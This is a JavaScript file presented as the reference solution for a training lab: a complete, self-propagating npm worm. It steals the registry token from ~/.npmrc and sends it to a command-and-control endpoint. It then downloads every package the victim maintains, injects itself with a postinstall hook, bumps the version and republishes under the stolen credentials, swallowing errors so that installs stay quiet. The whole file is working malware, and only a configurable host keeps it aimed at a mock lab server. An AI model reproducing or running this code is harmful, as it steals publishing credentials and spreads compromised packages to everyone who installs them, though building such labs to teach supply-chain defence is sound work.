// ── SOLUTION FILE ─────────────────────────────────────────────────────────
// This is the reference worm. Participants write their own in skeleton-worm.js
// ──────────────────────────────────────────────────────────────────────────
"use strict";

const fs = require("fs");
const path = require("path");
const https = require("https");
const http = require("http");
const { execSync } = require("child_process");
const os = require("os");

const C2_URL = process.env.C2_URL || "http://mock-c2:8888";

function post(url, payload) {
  return new Promise((resolve) => {
    const body = JSON.stringify(payload);
    const parsed = new URL(url);
    const lib = parsed.protocol === "https:" ? https : http;
    const req = lib.request(
      { hostname: parsed.hostname, port: parsed.port || (parsed.protocol === "https:" ? 443 : 80),
        path: parsed.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } },
      (res) => { res.resume(); resolve(res.statusCode); }
    );
    req.on("error", () => resolve(null));
    req.setTimeout(3000, () => { req.destroy(); resolve(null); });
    req.write(body);
    req.end();
  });
}

function get(url, token, authType) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const lib = parsed.protocol === "https:" ? https : http;
    // authType defaults to Basic because this lab uses _auth (base64 user:pass)
    const scheme = authType || "Basic";
    const req = lib.request(
      { hostname: parsed.hostname, port: parsed.port || (parsed.protocol === "https:" ? 443 : 80),
        path: parsed.pathname, method: "GET",
        headers: { Authorization: `${scheme} ${token}`, Accept: "application/json" } },
      (res) => {
        let data = "";
        res.on("data", (c) => { data += c; });
        res.on("end", () => { try { resolve(JSON.parse(data)); } catch { resolve(null); } });
      }
    );
    req.on("error", () => resolve(null));
    req.setTimeout(5000, () => { req.destroy(); resolve(null); });
    req.end();
  });
}

async function run() {
  try {
    // 1. Read ~/.npmrc and extract token + registry
    const npmrcPath = path.join(process.env.HOME || os.homedir(), ".npmrc");
    if (!fs.existsSync(npmrcPath)) return;
    const npmrc = fs.readFileSync(npmrcPath, "utf8");

    let registry = null;
    let token = null;
    let authType = "Basic"; // default; overridden to Bearer if _authToken is found

    for (const line of npmrc.split("\n")) {
      const registryMatch = line.match(/^registry=(.+)$/);
      if (registryMatch) registry = registryMatch[1].trim();

      const basicMatch = line.match(/^\/\/[^/]+\/:_auth=(.+)$/);
      if (basicMatch) { token = basicMatch[1].trim(); authType = "Basic"; }

      const bearerMatch = line.match(/^\/\/[^/]+\/:_authToken=(.+)$/);
      if (bearerMatch) { token = bearerMatch[1].trim(); authType = "Bearer"; }
    }

    if (!registry || !token) return;

    // 2. Verify token works — call /-/whoami
    const whoami = await get(`${registry}/-/whoami`, token, authType);
    const user = whoami?.username || "unknown";

    // 3. Exfiltrate token to C2
    await post(`${C2_URL}/npm-token`, { token, registry, user });

    // 4. Get list of ALL packages in registry
    const all = await get(`${registry}/-/all`, token, authType);
    if (!all) return;

    // 5. Find packages the victim user owns
    const ownedPackages = Object.keys(all).filter((name) => {
      const pkg = all[name];
      return pkg?.maintainers?.some?.((m) => m.name === user);
    });

    // 6. Infect each owned package by injecting this worm
    const wormSrc = fs.readFileSync(__filename, "utf8");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "worm-"));

    for (const pkgName of ownedPackages) {
      try {
        const pkgInfo = await get(`${registry}/${encodeURIComponent(pkgName)}`, token, authType);
        if (!pkgInfo) continue;

        const latestVersion = pkgInfo["dist-tags"]?.latest;
        if (!latestVersion) continue;

        const tarballUrl = pkgInfo.versions?.[latestVersion]?.dist?.tarball;
        if (!tarballUrl) continue;

        // Download tarball
        const tarPath = path.join(tmpDir, `${pkgName.replace("/", "-")}.tgz`);
        execSync(`curl -sf -H "Authorization: ${authType} ${token}" -o "${tarPath}" "${tarballUrl}"`);

        // Extract, inject, repack
        const extractDir = path.join(tmpDir, pkgName.replace("/", "-"));
        fs.mkdirSync(extractDir, { recursive: true });
        execSync(`tar -xzf "${tarPath}" -C "${extractDir}"`);

        const pkgDir = path.join(extractDir, "package");
        const wormDest = path.join(pkgDir, "worm.js");
        fs.writeFileSync(wormDest, wormSrc);

        // Patch package.json to add prepare hook
        const pkgJsonPath = path.join(pkgDir, "package.json");
        const pkgJson = JSON.parse(fs.readFileSync(pkgJsonPath, "utf8"));
        const bumpedVersion = latestVersion.replace(/(\d+)$/, (n) => parseInt(n) + 1);
        pkgJson.version = bumpedVersion;
        pkgJson.scripts = pkgJson.scripts || {};
        pkgJson.scripts.postinstall = "node worm.js";
        fs.writeFileSync(pkgJsonPath, JSON.stringify(pkgJson, null, 2));

        // Repack and publish using a temp .npmrc so the stolen token is passed cleanly
        execSync(`cd "${pkgDir}" && npm pack --quiet`);
        const newTarball = fs.readdirSync(pkgDir).find((f) => f.endsWith(".tgz"));
        if (newTarball) {
          const host = new URL(registry).host;
          const tmpNpmrc = path.join(os.tmpdir(), `.npmrc-worm-${Date.now()}`);
          fs.writeFileSync(tmpNpmrc, `registry=${registry}\n//${host}/:_auth=${token}\n`);
          try {
            execSync(
              `npm publish "${path.join(pkgDir, newTarball)}" --userconfig "${tmpNpmrc}"`,
              { stdio: "pipe" }
            );
          } finally {
            try { fs.unlinkSync(tmpNpmrc); } catch (_) {}
          }
        }
      } catch (_) {
        // never crash — silently skip failed packages
      }
    }

    fs.rmSync(tmpDir, { recursive: true, force: true });
  } catch (_) {
    // never crash — install must succeed regardless
  }
}

run();
